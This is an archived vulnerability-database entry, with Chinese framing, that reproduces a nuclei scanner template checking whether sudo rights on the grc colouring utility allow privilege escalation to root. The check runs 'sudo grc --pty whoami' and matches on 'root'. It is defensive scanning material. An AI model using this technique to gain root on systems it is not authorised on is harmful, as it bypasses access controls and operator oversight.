---
title: 'privesc-grc: grc - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: grc
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-grc.yaml
biupoc_url: https://poc.biu.life/ti/ulfmoOU1jILsL8g1FNGJ1Ibrf04j8NUli45jUgtKQZRmjyuP5pbzo-kSWsM517onXyVfwwpiwTHUJS3H
references:
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# privesc-grc: grc - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ulfmoOU1jILsL8g1FNGJ1Ibrf04j8NUli45jUgtKQZRmjyuP5pbzo-kSWsM517onXyVfwwpiwTHUJS3H) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：grc
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

grc is a command-line utility that enhances the output of other commands with color and style. It is commonly used to improve the readability of command output by adding color highlighting and formatting. grc can be configured to work with various commands and is often used to make log files and command output easier to interpret.

## PoC

```yaml
id: privesc-grc

info:
  name: grc - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    grc is a command-line utility that enhances the output of other commands with color and style. It is commonly used to improve the readability of command output by adding color highlighting and formatting. grc can be configured to work with various commands and is often used to make log files and command output easier to interpret.
  reference:
    - https://gtfobins.github.io/gtfobins/grc/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,grc,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      grc --pty whoami

  - engine:
      - sh
      - bash
    source: |
      sudo grc --pty whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4b0a00483046022100aa0da4fa9606716a03728fdacb92e4385d04bc0491115d887e3292bfea3835f10221009606e7d51f737fcd360e1ba6df9e915c3660f422919f7c9c97cf7b8fb7d19e40:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-grc-grc-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-grc-grc-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-grc.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
